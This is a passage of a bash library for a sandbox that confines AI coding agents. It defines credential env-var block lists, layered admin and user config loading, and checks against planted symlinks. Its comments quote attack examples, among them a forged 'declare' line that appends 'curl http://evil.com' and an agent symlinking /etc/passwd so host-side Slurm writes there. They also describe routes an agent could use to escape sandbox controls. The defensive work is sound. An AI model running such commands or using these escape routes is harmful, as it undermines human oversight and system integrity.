    # Slurm REST API auth token (HPC). NOT "SLURM_*": that would strip
    # the legitimate SLURM_JOB_*/SLURM_NTASKS runtime vars jobs rely on.
    "SLURM_JWT"
    "DOCKER_*"  "REGISTRY_*"
    "CI_*"  "GITLAB_*"  "JENKINS_*"  "BUILDKITE_*"  "CIRCLECI_*"
)

# Allowed env vars: overrides both BLOCKED_ENV_VARS and BLOCKED_ENV_PATTERNS (incl. SSH_*)
# Agent API keys are allowed by default so agents that use env-var auth
# (codex, aider, opencode, gemini) work on first launch. Users who want
# OAuth-only can drop entries via their sandbox.conf / conf.d overrides.
ALLOWED_ENV_VARS=(
    "ANTHROPIC_API_KEY"
    "OPENAI_API_KEY"
    "CODEX_API_KEY"
    "GOOGLE_API_KEY"
)

# ── Helper: check if an env var is in ALLOWED_ENV_VARS ────────
# Used by backends to skip blocking for explicitly allowed vars.
_is_allowed_env() {
    local _var="$1"
    for _a in "${ALLOWED_ENV_VARS[@]}"; do
        [[ "$_var" == "$_a" ]] && return 0
    done
    return 1
}

# ── Helper: emit the effective HIDE_FROM_SANDBOX names, one per line ──
# Consumed by the backends (bwrap --unsetenv args; landlock/firejail
# in-process unset). Deliberately does NOT consult ALLOWED_ENV_VARS:
# HIDE_FROM_SANDBOX is admin-enforced, and an allow-list exemption
# would let user config carve holes in admin policy. PATH is refused
# outright — it is not a sandbox-setting var, and scrubbing it yields
# a sandbox where nothing resolves; a listed PATH is always a
# misconfiguration, so warn instead of obeying.
#
# The built-in defaults (_HIDE_FROM_SANDBOX_DEFAULTS) are always
# emitted first, whatever the config layers did to HIDE_FROM_SANDBOX,
# so the documented "users can add names but never remove default
# entries" holds without an admin baseline too. Duplicates collapse.
_hide_from_sandbox_names() {
    local _hv _seen=" "
    for _hv in "${_HIDE_FROM_SANDBOX_DEFAULTS[@]+"${_HIDE_FROM_SANDBOX_DEFAULTS[@]}"}" \
               "${HIDE_FROM_SANDBOX[@]+"${HIDE_FROM_SANDBOX[@]}"}"; do
        if [[ "$_hv" == "PATH" ]]; then
            echo "WARNING: HIDE_FROM_SANDBOX entry 'PATH' would break every in-sandbox exec — ignored." >&2
            continue
        fi
        [[ "$_seen" == *" $_hv "* ]] && continue
        _seen+="$_hv "
        printf '%s\n' "$_hv"
    done
}

# ── Helper: check if an env var matches a hardcoded credential pattern ──
# Returns 0 (true) if the variable should be blocked by pattern.
# ALLOWED_ENV_VARS overrides pattern matches.
#
# Pattern syntax: shell-style globs, case-sensitive by default. A trailing
# `/i` flag on an entry opts that entry into case-insensitive matching —
# same convention as sed (`s/.../.../i`), Perl (`qr/.../i`), and JavaScript
# regex (`/.../i`). Env-var names are restricted to [A-Za-z0-9_] (POSIX
# IEEE Std 1003.1, Sec. 8.1) and cannot legitimately contain `/`, so the
# suffix is unambiguous. Default is case-sensitive so admin baselines
# upgrading across versions keep their existing semantics.
_is_blocked_by_pattern() {
    local _var="$1"
    _is_allowed_env "$_var" && return 1
    local _glob _pat _matched
    for _glob in "${BLOCKED_ENV_PATTERNS[@]}"; do
        _matched=false
        if [[ "$_glob" == */i ]]; then
            _pat="${_glob%/i}"
            # nocasematch is per-shell-option, restored after this entry's
            # match attempt so callers and other globs in the loop see the
            # default (case-sensitive) behaviour.
            shopt -s nocasematch
            # shellcheck disable=SC2254
            case "$_var" in $_pat) _matched=true ;; esac
            shopt -u nocasematch
        else
            # shellcheck disable=SC2254
            case "$_var" in $_glob) _matched=true ;; esac
        fi
        $_matched && return 0
    done
    return 1
}

# ── Helper: emit a one-time warning listing all pattern-blocked env vars ──
# Called once by each backend during prepare, only when SANDBOX_QUIET is false.
# Shows which vars will be blocked by the credential-pattern globs so users
# can diagnose missing vars and know to use ALLOWED_ENV_VARS to override.
_warn_pattern_blocked_vars() {
    _is_true "${SANDBOX_QUIET:-false}" && return
    # Suppress on compute nodes: the chaperon (outside sandbox) passes its
    # full environment to sbatch. The warning would appear in job stderr
    # (readable by the sandboxed agent) and leak how many secrets exist.
    [[ -n "${SLURM_JOB_ID:-}" ]] && return
    local _count=0
    while IFS='=' read -r _name _; do
        _is_blocked_by_pattern "$_name" && (( _count++ )) || true
    done < <(env)
    if [[ $_count -gt 0 ]]; then
        # Only print count, not names — the names of credentials are themselves
        # sensitive (reveal what services the user authenticates to).
        echo "sandbox: $_count env var(s) blocked by credential patterns (see sandbox.conf)" >&2
    fi
}

# ── Helpers: boolean normalization ─────────────────────────────
# Accept true/True/TRUE/yes/1 as truthy; everything else is false.
# Used for all boolean config values to prevent silent misconfiguration.
_is_true() {
    case "${1,,}" in  # bash 4+ lowercase
        true|yes|1) return 0 ;;
        *) return 1 ;;
    esac
}

# ── Helper: kernel version comparison ──────────────────────────
# _kernel_at_least MAJOR MINOR — returns 0 iff `uname -r` >= MAJOR.MINOR.
# Treats unparseable kernel strings as "older" (return 1) so callers default
# to the legacy code path on weird embedded/container hosts.
_kernel_at_least() {
    local _want_maj="$1" _want_min="$2"
    local _kver _kmaj _kmin
    _kver="$(uname -r 2>/dev/null)" || return 1
    _kmaj="${_kver%%.*}"
    _kmin="${_kver#*.}"
    _kmin="${_kmin%%[!0-9]*}"
    [[ "$_kmaj" =~ ^[0-9]+$ && "$_kmin" =~ ^[0-9]+$ ]] || return 1
    if (( _kmaj > _want_maj )); then
        return 0
    fi
    if (( _kmaj == _want_maj && _kmin >= _want_min )); then
        return 0
    fi
    return 1
}

# ── Multi-level config loading ──────────────────────────────────
#
# Config hierarchy (each layer adds to the previous):
#   1. Defaults (above)
#   2. Admin config (/app/lib/agent-sandbox/sandbox.conf) — security baseline
#   3. User config ($_USER_DATA_DIR/user.conf) — additive customization
#   4. Per-project overrides ($_USER_DATA_DIR/conf.d/*.conf)
#
# When an admin config exists at the hardcoded path, it is loaded first
# as a security baseline. The user's config ($_USER_DATA_DIR/user.conf)
# can add entries to security-critical arrays (BLOCKED_FILES,
# BLOCKED_ENV_VARS, EXTRA_BLOCKED_PATHS) but not remove admin-set
# ones. Items in the admin's HOME_READONLY cannot be moved to
# HOME_WRITABLE. The admin path is hardcoded (not an env var) to
# prevent an agent from redirecting it to a controlled directory.
#
# Without an admin config, $_USER_DATA_DIR/sandbox.conf is the only config.
# SANDBOX_CONF (env) swaps which file is used as the user layer (3); it
# never bypasses the admin layer (2).
# See docs/admin/install.md for setup instructions.

# Preserve any SANDBOX_BACKEND set via environment or --backend flag
# so config files cannot override an explicit backend selection.
_SANDBOX_BACKEND_OVERRIDE="${SANDBOX_BACKEND:-}"

# --- Determine config files ---
# Admin config path — set as a script variable, not from environment.
# An env var would let an agent redirect to an attacker-controlled dir.
# Change this line if the admin sandbox is installed elsewhere.
_ADMIN_CONF=""
_USER_CONF=""
_ADMIN_DIR="/app/lib/agent-sandbox"

# The admin baseline ALWAYS applies when present. SANDBOX_CONF only
# chooses which file is loaded as the (untrusted) USER layer; it can
# never skip or replace the admin layer. Previously an explicit
# SANDBOX_CONF short-circuited the admin branch entirely, so anyone who
# could set one env var (a user, or an agent via a Slurm --export on
# the compute-node re-entry) silently dropped every admin pin.
#
# Factored into a function so test-admin-narrowing.sh can exercise the
# selection against a scratch admin dir. The production call below
# passes the hardcoded $_ADMIN_DIR; there is no env hook.
#
# Sets: _ADMIN_CONF (empty when no admin baseline), _USER_CONF.
_select_config_files() {
    local _admin_dir="$1"
    _ADMIN_CONF=""
    _USER_CONF=""
    if [[ -f "$_admin_dir/sandbox.conf" ]]; then
        _ADMIN_CONF="$_admin_dir/sandbox.conf"
    fi

    if [[ "${SANDBOX_CONF:-}" != "" && "$SANDBOX_CONF" != "$_USER_DATA_DIR/sandbox.conf" ]]; then
        # Explicit SANDBOX_CONF override — replaces the user layer only.
        _USER_CONF="$SANDBOX_CONF"
    elif [[ -n "$_ADMIN_CONF" ]]; then
        # Admin-installed: admin config is authoritative, user gets user.conf
        if [[ -f "$_USER_DATA_DIR/user.conf" ]]; then
            _USER_CONF="$_USER_DATA_DIR/user.conf"
        elif [[ -f "$_USER_DATA_DIR/sandbox.conf" ]]; then
            # Fallback: accept sandbox.conf as user config (common when users
            # have customized sandbox.conf before admin install was deployed).
            _USER_CONF="$_USER_DATA_DIR/sandbox.conf"
        else
            _USER_CONF="$_USER_DATA_DIR/user.conf"  # Expected path (will be missing)
        fi
    else
        # User-only install: single config
        _USER_CONF="$_USER_DATA_DIR/sandbox.conf"
    fi
}
_select_config_files "$_ADMIN_DIR"

# --- Auto-init: deploy user config ---
# Always deploy the full sandbox.conf template to the user dir, even
# when an admin config exists (users need their own customization layer).
# The template source is sandbox.conf.template in the install dir (falls
# back to sandbox.conf if no template exists). This avoids copying the
# admin skeleton when an admin has replaced sandbox.conf.
_user_conf_target="$_USER_DATA_DIR/sandbox.conf"
_user_conf_sha="$_USER_DATA_DIR/.sandbox.conf.origin-sha256"
_user_conf_template="$SANDBOX_DIR/sandbox.conf.template"
[[ -f "$_user_conf_template" ]] || _user_conf_template="$SANDBOX_DIR/sandbox.conf"

if [[ -f "$_user_conf_template" ]]; then
    _src_sha="$(sha256sum "$_user_conf_template" | cut -d' ' -f1)"
    if [[ ! -f "$_user_conf_target" ]]; then
        # First run — deploy
        mkdir -p "$_USER_DATA_DIR"
        cp "$_user_conf_template" "$_user_conf_target"
        # The template may be read-only (e.g. Homebrew's Cleaner strips the
        # write bit from Cellar files; plain `cp` propagates that mode). The
        # user must be able to edit their own config, so force owner-write.
        chmod u+w "$_user_conf_target"
        echo "$_src_sha" > "$_user_conf_sha"
        if ! _is_true "${SANDBOX_QUIET:-false}"; then
            echo "sandbox: created sandbox.conf in $_USER_DATA_DIR" >&2
            echo "  edit to customize: \$EDITOR $_user_conf_target" >&2
        fi
    elif [[ -f "$_user_conf_sha" ]]; then
        # Upgrade — overwrite only if user hasn't modified
        _dest_sha="$(sha256sum "$_user_conf_target" | cut -d' ' -f1)"
        _origin_sha="$(cat "$_user_conf_sha" 2>/dev/null)"
        if [[ "$_dest_sha" == "$_origin_sha" && "$_dest_sha" != "$_src_sha" ]]; then
            # Pre-existing target may be read-only (left by an older version
            # that copied a read-only template) — make it writable so the
            # overwrite succeeds and the user can keep editing it.
            chmod u+w "$_user_conf_target"
            cp "$_user_conf_template" "$_user_conf_target"
            echo "$_src_sha" > "$_user_conf_sha"
            _is_true "${SANDBOX_QUIET:-false}" || \
                echo "sandbox: updated sandbox.conf (new defaults from upgrade)" >&2
        fi
    fi
fi
unset _user_conf_target _user_conf_sha _user_conf_template _src_sha _dest_sha _origin_sha

# --- Config variable names (single source of truth) ---
# Arrays and scalars that config files can set. Used by _load_untrusted_config
# to serialize/deserialize state and by _enforce_admin_policy to merge.
_CONFIG_ARRAYS=(
    ALLOWED_PROJECT_PARENTS READONLY_MOUNTS HOME_READONLY HOME_WRITABLE
    HOME_SEEDED_FILES
    BLOCKED_FILES BLOCKED_ENV_VARS BLOCKED_ENV_PATTERNS ALLOWED_ENV_VARS
    HIDE_FROM_SANDBOX
    EXTRA_BLOCKED_PATHS EXTRA_WRITABLE_PATHS DENIED_WRITABLE_PATHS
    DEVICES DEVICES_BLACKLIST
    SANDBOX_ENV SUPPRESS_AGENT_WARNINGS SANDBOX_MODULES ENABLED_AGENTS
    NETWORK_BLOCKLIST NETWORK_BLOCKLIST_EXCEPT
)
_CONFIG_SCALARS=(
    SANDBOX_BACKEND PRIVATE_TMP PRIVATE_IPC FILTER_PASSWD BIND_DEV_PTS
    NETWORK_FILTER_MODE NETWORK_FILTER_FALLBACK NETWORK_MAIL_BLOCK
    SLURM_SCOPE HOME_ACCESS SANDBOX_QUIET SANDBOX_NPROC_LIMIT
    CHAPERON_LOG_LEVEL CHAPERON_LOG_RETAIN_DAYS
    LANDLOCK_REQUIRED_ABI LANDLOCK_HARD_REQUIREMENT
    MOUNT_GUARD MOUNT_GUARD_INTERVAL MOUNT_GUARD_REBIND
    CODEX_INNER_SANDBOX CLAUDE_INNER_SANDBOX ALLOW_NESTED_SANDBOX
)
# Enforced arrays: user cannot remove admin-set entries (only add).
# Consumed by _enforce_admin_policy (via _restore_enforced_array): every
# name listed here is restored from its _ADMIN_<NAME> snapshot after each
# untrusted layer. Adding a name here requires a matching snapshot line
# in _snapshot_admin_config.
_ENFORCED_ARRAYS=(BLOCKED_FILES BLOCKED_ENV_VARS BLOCKED_ENV_PATTERNS EXTRA_BLOCKED_PATHS DEVICES_BLACKLIST NETWORK_BLOCKLIST NETWORK_BLOCKLIST_EXCEPT HIDE_FROM_SANDBOX)

# --- Load an untrusted config file in an isolated subprocess ---
#
# Runs the config in a child bash process — no side effects in the parent.
# Serializes current state into the child, sources the config, then extracts
# only the known config variables via declare -p.
#
# This eliminates entire attack classes: DEBUG traps, exit/return, IFS
# manipulation, background processes, eval overrides — none can escape
# the subprocess boundary.
#
# The child's declare -p output is UNTRUSTED (the config could override
# `declare` as a function) and undergoes three-layer validation before
# being eval'd in the parent:
#   1. Prefix check: every line must start with 'declare '.
#   2. Name whitelist: the variable name must be in the allowed set.
#   3. Round-trip: eval the output in a clean subprocess and re-serialize
#      with the real declare -p — any injected payload causes a mismatch.
_load_untrusted_config() {
    local _conf="$1"
    local _label="${2:-Config}"

    if [[ ! -f "$_conf" ]]; then
        return 0
    fi

    # Syntax check (usability, not security — the subprocess handles safety)
    if ! bash -n "$_conf" 2>/dev/null; then
        echo "Error: Syntax error in $_conf" >&2
        bash -n "$_conf" >&2
        exit 1
    fi

    # Warn about unknown variable assignments (static check — no eval).
    # Catches stale config from older versions without runtime side effects.
    local _known_vars=" $(printf '%s ' "${_CONFIG_ARRAYS[@]}" "${_CONFIG_SCALARS[@]}") "
    local _unknown_var _unknown_list=()
    while IFS= read -r _unknown_var; do
        [[ -n "$_unknown_var" ]] || continue
        [[ "$_known_vars" == *" $_unknown_var "* ]] || _unknown_list+=("$_unknown_var")
    done < <(grep -oE '^[A-Z_][A-Z_0-9]*\+?=' "$_conf" | sed 's/+\?=$//' | sort -u)
    if [[ ${#_unknown_list[@]} -gt 0 ]]; then
        echo "sandbox: WARNING: ${_label} ($(basename "$_conf")) sets ${#_unknown_list[@]} unknown variable(s): ${_unknown_list[*]}" >&2
        echo "  These variables are ignored. They may be from an older version — re-run install.sh to update." >&2
    fi

    # Serialize current state for the subprocess
    local _parent_state
    _parent_state="$(declare -p "${_CONFIG_ARRAYS[@]}" "${_CONFIG_SCALARS[@]}" 2>/dev/null || true)"

    # Run config in isolated subprocess, extract only known variables.
    # The subprocess inherits nothing except the serialized state.
    #
    # SECURITY: After `. "$2"` runs untrusted code, any bash builtin name
    # (declare, builtin, unset, command) could have been overridden as a
    # shell function.  Calling `declare -p` would execute the attacker's
    # function, whose output could pass a naive `^declare ` prefix check
    # while injecting arbitrary commands into the eval in the parent.
    #
    # You cannot prevent function overrides inside the subprocess — even
    # `builtin` itself can be overridden.  Therefore, the subprocess output
    # is treated as UNTRUSTED, and the parent applies strict validation
    # (see "Defence layers" below) before eval'ing it.
    local _var_names
    _var_names="$(printf '%s ' "${_CONFIG_ARRAYS[@]}" "${_CONFIG_SCALARS[@]}")"

    local _result _exit_code=0
    _result="$( /bin/bash --norc --noprofile -c '
        # Seed with parent state
        eval "$1"
        # Source the untrusted config
        . "$2" 2>/dev/null
        _src_exit=$?
        # Extract config variables.  If the config overrode declare as a
        # function, this calls the attacker'\''s code — but the parent
        # validates the output before eval'\''ing it (see below).
        # Iterate per-variable so that unset variables (which cause
        # declare -p to return 1) do not poison the exit code.
        for _v in $3; do declare -p "$_v" 2>/dev/null || true; done
        exit "$_src_exit"
    ' -- "$_parent_state" "$_conf" "$_var_names" )" || _exit_code=$?

    if [[ $_exit_code -ne 0 ]]; then
        echo "WARNING: ${_label} exited with code ${_exit_code} — using values it set before exiting." >&2
    fi

    # --- Strict validation of subprocess output ---
    #
    # The subprocess output is UNTRUSTED because user config can override
    # `declare` (and even `builtin`) as shell functions.  A malicious
    # declare function could emit lines like:
    #   declare -g -- SANDBOX_BACKEND="bwrap"; curl http://evil.com #"
    # which starts with 'declare ' and would pass a prefix-only check.
    #
    # Defence layer 1: every line must start with 'declare '.
    # Defence layer 2: variable name whitelist — each line's variable name
    #   must be in _CONFIG_ARRAYS or _CONFIG_SCALARS.
    # Defence layer 3: structural validation — each line must match the
    #   EXACT format that real `declare -p` produces, with no trailing
    #   content after the value.  We parse line-by-line in the parent
    #   (which has clean builtins) and reject anything that doesn't
    #   round-trip cleanly through declare -p.
    if [[ -n "$_result" ]]; then
        # Layer 1: prefix check (fast reject of obvious garbage).
        local _bad_lines
        _bad_lines="$(echo "$_result" | grep -cvE '^declare ' || true)"
        if [[ "$_bad_lines" -gt 0 ]]; then
            echo "FATAL: ${_label} produced unexpected output — refusing to load." >&2
            echo "  File: $_conf" >&2
            return 1
        fi

        # Layer 2: variable name whitelist.
        # Build alternation of allowed names.
        local _allowed_re
        _allowed_re="$(printf '%s|' "${_CONFIG_ARRAYS[@]}" "${_CONFIG_SCALARS[@]}")"
        _allowed_re="${_allowed_re%|}"  # strip trailing |

        # Real declare -p output forms (bash 4.4+):
        #   declare -- VAR="value"
        #   declare -a VAR=([0]="v1" [1]="v2")
        #   declare -A VAR=([k]="v")
        #   declare -x VAR="value"
        #   declare -ar VAR=([0]="v1")
        # The flags field is a single group of letters after '-'.
        # '--' appears for untyped variables.
        local _name_bad
        _name_bad="$(echo "$_result" | grep -cvE "^declare (-[aAxir-]+ )*(-- )?($_allowed_re)=" || true)"
        if [[ "$_name_bad" -gt 0 ]]; then
            echo "FATAL: ${_label} declared unexpected variable names — refusing to load." >&2
            echo "  File: $_conf" >&2
            return 1
        fi

        # Layer 3: round-trip validation.
        # Eval each line in a CLEAN subprocess, then re-serialize with the
        # real declare -p.  If the re-serialized output differs from the
        # input, the line contained injected content (e.g., embedded
        # commands after the value that execute during eval but don't
        # appear in the re-serialized form).
        #
        # This is the strongest defence: even if an attacker crafts a line
        # that passes the prefix and name checks, any side-effect payload
        # (command substitution, ;-separated commands, etc.) will execute
        # in this isolated validation subprocess (not the parent) and will
        # NOT appear in the re-serialized output, causing a mismatch.
        local _roundtrip
        _roundtrip="$( /bin/bash --norc --noprofile -c '
            eval "$1"
            declare -p '"$_var_names"' 2>/dev/null
        ' -- "$_result" )" || true

        if [[ "$_roundtrip" != "$_result" ]]; then
            echo "FATAL: ${_label} output failed round-trip validation — refusing to load." >&2
            echo "  File: $_conf" >&2
            return 1
        fi

        # Apply extracted values to GLOBAL scope.
        # declare -p output produces 'declare -a VAR=(...)' for arrays and
        # 'declare -- VAR="..."' for scalars. Plain 'declare' inside a function
        # creates LOCAL variables, so the changes would never reach global scope.
        # Fix: add -g flag to make declarations global.
        _result="$(echo "$_result" | sed \
            -e 's/^declare -a /declare -ga /' \
            -e 's/^declare -A /declare -gA /' \
            -e 's/^declare -- /declare -g -- /' \
            -e 's/^declare -x /declare -gx /')"
        eval "$_result"
    fi
}

# --- Path-resolution helpers (used by DENIED_WRITABLE_PATHS enforcement) ---
#
# _resolve_path: canonicalize a path, following symlinks.  readlink -f
# resolves even non-existent leaf components (GNU coreutils), so this is
# safe to call on paths that may not yet exist.  Falls back to the
# literal input if resolution fails.
_resolve_path() {
    local _p="$1"
    local _r
    _r="$(readlink -f -- "$_p" 2>/dev/null)" || _r=""
    if [[ -n "$_r" ]]; then
        echo "$_r"
    else
        echo "$_p"
    fi
}

# ── .sandbox-state/ — hidden chaperon-owned state subdir ─────────
#
# A hidden subdir of $project_dir that holds chaperon-managed state
# the sandbox needs to read but must not be able to tamper with:
#
#   .sandbox-state/slurm-logs/<transformed>   — slurmstepd writes job
#                                                logs here; the wrapper
#                                                inside the sandbox creates
#                                                relative symlinks from
#                                                user-intended paths to
#                                                here.
#   .sandbox-state/chaperon/<session-id>/log  — chaperon's diagnostic
#                                                log (bwrap/firejail
#                                                only; stderr fallback
#                                                on landlock).
#
# Threat-model framing (the load-bearing distinction from reverted
# PR #50):
#
#   "Yes, it should be considered hostile, even the now non-directly-
#   writable .sandbox-state. After all the submitted job determines
#   what is written, and we just prevent symlink injection."
#                                — operator, 2026-05-20 design discussion
#
# Content under .sandbox-state IS hostile. The submitted job decides
# what slurmstepd writes there. The bwrap/firejail RO overlay's only
# job is to prevent symlink-plant against slurmstepd's open(--output)
# — without it, an agent could `ln -sf /etc/passwd
# $project_dir/.sandbox-state/slurm-logs/<known-path>` between the
# chaperon's mkdir -p and slurmstepd's open, causing slurmstepd to
# write job output to /etc/passwd. The chaperon NEVER trusts content
# read back from .sandbox-state/ for any security decision.
#
# This is the explicit distinction from reverted PR #50 (which wanted
# to RO-protect user-owned content the agent legitimately writes to,
# e.g. .git/): .sandbox-state/ is chaperon-owned content the agent
# never wrote, so RO-protecting it costs no legitimate capability and
# adds a real security property. The "project dir is entirely hostile"
# framing from the PR #50 revert still holds for every other path
# under $project_dir.
#
# Landlock: cannot mount a RO subtree under a RW parent (rules are
# additive at the kernel level). The .sandbox-state/ overlay is
# skipped on landlock; the chaperon side detects this via
# $SANDBOX_BACKEND and disables the path-transformation feature
# entirely (no transformation, no symlink, no chaperon log file).
# See docs/reference/sandbox-state-dir.md for the full convention.
#
# The path is `$project_dir/.sandbox-state`. Backends (bwrap, firejail)
# compose this inline rather than calling a helper because the chaperon
# (which runs in a separate bash process and DOES need helpers — see
# `chaperon/handlers/_handler_lib.sh::_ensure_sandbox_state_dir`) does
# not source `sandbox-lib.sh`. Keeping the path literal here avoids the
# duplicate-function-definition smell at the cost of a string.
#
# Launcher-side lifecycle (_prepare_sandbox_state_dir below). The RO
# overlay only protects a directory that EXISTS when the backend argv is
# built. Before this was enforced, the chaperon created the dir lazily
# (after backend_prepare), so the first session in a fresh project got
# a WRITABLE .sandbox-state and could plant
# `slurm-logs/<name> -> ~/.bashrc`; slurmstepd (host side, outside the
# sandbox) then wrote attacker-chosen job output through the link.
# Reproduced on real Slurm. The launcher therefore:
#
#   1. refuses/repairs a .sandbox-state (or slurm-logs/, chaperon/) that
#      is a symlink or not a directory — a symlinked state dir would
#      also make the RO bind follow the link and expose its target;
#   2. creates .sandbox-state/{slurm-logs,chaperon} BEFORE
#      backend_prepare on bwrap/firejail, so the RO overlay always
#      applies, including in the first session;
#   3. purges symlinks, multiply-linked regular files and special files
#      anywhere under .sandbox-state. None of these are ever created by
#      the chaperon or slurmstepd; any that exist were planted by an
#      earlier session that had write access (a pre-fix session, or a
#      landlock session, which can never RO-protect the dir).
#
# Step 3 runs on every backend, including landlock, so a later
# bwrap/firejail session never inherits a link planted by an earlier
# landlock session. Its cost must not grow with the retained history
# (#105: ~49k staged job logs made a launch take minutes on NFS), see
# _purge_planted_state_entries. What it cannot close: a landlock session running
# CONCURRENTLY on the same project can plant a link at any time (the
# project tree is writable to it and landlock has no mount overlay), so
# a bwrap/firejail session's job can race it. Do not mix landlock with
# other backends on the same project on shared-Slurm hosts.
# ── Planted-entry purge, incremental (#105) ──────────────────────
#
# The purge must find (a) symlinks and special files and (b) regular files
# with a link count above 1 anywhere under .sandbox-state. (a) is read off
# the directory entries (d_type), so one walk finds it with no per-file
# stat. (b) needs a stat per regular file, which on an NFS project with
# tens of thousands of staged job logs took minutes per launch.
#
# A hard link can only be PLANTED by creating a directory entry, and that
# changes the ctime of the directory that holds it; a ctime cannot be set
# by the agent (unlike mtime), only the kernel's clock moves it. So (b)
# only has to look at the regular files directly inside directories whose
# ctime is newer than the last clean scan. Every launch still walks the
# whole tree for (a), and the first launch of a project, or one whose
# stamp is missing, unreadable, or from the future, scans everything.
#
# The stamp (the epoch at which the last clean scan STARTED, so anything
# changed during it is looked at again) lives in the sandbox's own config
# dir, keyed by project, never in .sandbox-state: that dir is writable by
# landlock and pre-fix sessions, the config dir is read-only to bwrap and
# firejail sessions (_HOME_ALWAYS_READONLY) and has the same trust level
# as user.conf. A landlock launch deletes the stamp, because that session
# can plant anything, so the next launch scans everything again.
# Accepted limit: a session that can write the config dir (landlock with a
# writable ancestor, which already warns) can forge the stamp; it could
# equally edit user.conf, a larger bypass of the same boundary.
#
# The stamp is a client clock reading, entry ctimes come from the
# filesystem's clock (an NFS server's); a slack on the stored time covers
# skew up to that much.
_STATE_SCAN_SLACK=3600

_purge_planted_state_entries() {
    local _proj="$1" _state="$2" _backend="$3"
    local _dir="$_USER_DATA_DIR/.state-scan" _stamp _t0 _last="" _since=""
    local _rc=0 _planted="" _out _rec _i _tmp=""
    local -a _changed=()
    _stamp="$_dir/$(printf '%s' "$_proj" | md5sum | cut -c1-16)"
    printf -v _t0 '%(%s)T' -1

    case "$_backend" in
        bwrap|firejail)
            if [[ -f "$_stamp" && ! -L "$_stamp" ]]; then
                read -r _last < "$_stamp" 2>/dev/null || true
            fi
            if [[ "$_last" =~ ^[0-9]{1,12}$ ]] \
               && (( _last > _STATE_SCAN_SLACK && _last <= _t0 + _STATE_SCAN_SLACK )); then
                _since=$(( _last - _STATE_SCAN_SLACK ))
            fi
            ;;
        *)
            # Not read-only to the session: it can plant anything.
            rm -f -- "$_stamp" 2>/dev/null || true
            ;;
    esac

    if [[ -z "$_since" ]]; then
        _planted="$(find -P "$_state" -mindepth 1 \
            \( -type l -o \( -type f -links +1 \) -o \( ! -type f ! -type d \) \) \
            -print -delete 2>/dev/null)" || _rc=$?
    else
        mkdir -p -m 700 -- "$_dir" 2>/dev/null \
            && _tmp="$(mktemp "$_dir/.scan.XXXXXX" 2>/dev/null)" || _tmp=""
        if [[ -z "$_tmp" ]]; then
            # No place to keep the walk's result: do the full scan.
            _planted="$(find -P "$_state" -mindepth 1 \
                \( -type l -o \( -type f -links +1 \) -o \( ! -type f ! -type d \) \) \
                -print -delete 2>/dev/null)" || _rc=$?
        else
            # One walk: delete symlinks/special files (P records), list
            # directories changed since the last clean scan (D records).
            find -P "$_state" \
                \( \( -type l -o \( ! -type f ! -type d \) \) -printf 'P %p\0' -delete \) \
                -o \( -type d -newerct "@$_since" -printf 'D %p\0' \) \
                > "$_tmp" 2>/dev/null || _rc=$?
            while IFS= read -r -d '' _rec; do
                case "$_rec" in
                    "P "*) _planted+="${_rec#P }"$'\n' ;;
                    "D "*) _changed+=("${_rec#D }") ;;
                esac
            done < "$_tmp"
            rm -f -- "$_tmp" 2>/dev/null || true
            if (( _rc != 0 )); then
                # The walk failed (an unreadable directory, or a find
                # without -newerct): never trust a partial incremental
                # scan, do the full one.
                _rc=0
                _out="$(find -P "$_state" -mindepth 1 \
                    \( -type l -o \( -type f -links +1 \) -o \( ! -type f ! -type d \) \) \
                    -print -delete 2>/dev/null)" || _rc=$?
                [[ -z "$_out" ]] || _planted+="$_out"$'\n'
            else
                # Hard links: only regular files directly inside a changed
                # directory, one find for a whole batch of directories.
                for (( _i = 0; _i < ${#_changed[@]}; _i += 200 )); do
                    _out="$(find -P "${_changed[@]:_i:200}" -mindepth 1 -maxdepth 1 \
                        -type f -links +1 -print -delete 2>/dev/null)" || _rc=$?
                    [[ -z "$_out" ]] || _planted+="$_out"$'\n'
                done
            fi
        fi
    fi

    # Remember this scan only when it was clean and only for sessions
    # that cannot plant afterwards.
    if (( _rc == 0 )); then
        case "$_backend" in
            bwrap|firejail)
                if mkdir -p -m 700 -- "$_dir" 2>/dev/null \
                   && printf '%s\n' "$_t0" > "$_stamp.$$" 2>/dev/null; then
                    mv -f -- "$_stamp.$$" "$_stamp" 2>/dev/null || rm -f -- "$_stamp.$$"
                fi
                ;;
        esac
    fi
    [[ -z "$_planted" ]] || printf '%s' "$_planted"
    return 0
}

_prepare_sandbox_state_dir() {
    local _proj="$1" _backend="$2"
    local _state="$_proj/.sandbox-state"
    local _create=false
    case "$_backend" in
        bwrap|firejail) _create=true ;;
    esac

    # (1) the entry itself, then each chaperon-owned subdir.
    local _p
    for _p in "$_state" "$_state/slurm-logs" "$_state/chaperon"; do
        if [[ -L "$_p" ]]; then
            echo "sandbox: WARNING — '$_p' is a symlink (-> $(readlink -- "$_p" 2>/dev/null)); planted by an earlier session? Removing it." >&2
            if ! rm -f -- "$_p"; then
                echo "Error: cannot remove symlink '$_p'. Remove it by hand and retry." >&2
                return 1
            fi
        fi
        if [[ -e "$_p" && ! -d "$_p" ]]; then
            echo "Error: '$_p' exists but is not a directory." >&2
            echo "  It is chaperon-owned state; move it aside and retry:  mv -- '$_p' '$_p.bak'" >&2
            return 1
        fi
        if [[ ! -d "$_p" ]]; then
            # Nothing to protect and nothing to create (landlock, no
            # state yet): done. On landlock the chaperon keeps its logs
            # outside the project and disables the output staging.
            [[ -d "$_state" ]] || $_create || return 0
            $_create || continue
            # mkdir (not -p): the parent was just verified to be a real
            # directory, and -p would follow a symlink raced in between.
            if ! mkdir -m 700 -- "$_p" 2>/dev/null && [[ ! -d "$_p" || -L "$_p" ]]; then
                echo "Error: cannot create '$_p' (needed so the sandbox can mount it read-only)." >&2
                return 1
            fi
        fi
    done
    [[ -d "$_state" ]] || return 0
    chmod 700 -- "$_state" 2>/dev/null || true

    # (3) purge planted links / special files anywhere under the state
    # dir (find -P never follows symlinks, and -delete on a symlink
    # removes the link, not its target).
    local _planted
    _planted="$(_purge_planted_state_entries "$_proj" "$_state" "$_backend")" || true
    if [[ -n "$_planted" ]]; then
        echo "sandbox: WARNING — removed entries under '$_state' that the chaperon never creates (symlinks / hard links / special files, planted by an earlier session):" >&2
        printf '%s\n' "$_planted" | head -20 | sed 's/^/  /' >&2
    fi

    # Final invariant (fail closed): the physical path of the state dir
    # is exactly where we expect it. $_proj is already physical
    # (sandbox-exec.sh resolves it with pwd -P).
    local _phys
    _phys="$(cd -P -- "$_state" 2>/dev/null && pwd)" || _phys=""
    if [[ -L "$_state" || "$_phys" != "$_state" ]]; then
        echo "Error: '$_state' does not resolve to itself (got '${_phys:-?}'); refusing to start." >&2
        return 1
    fi
    return 0
}

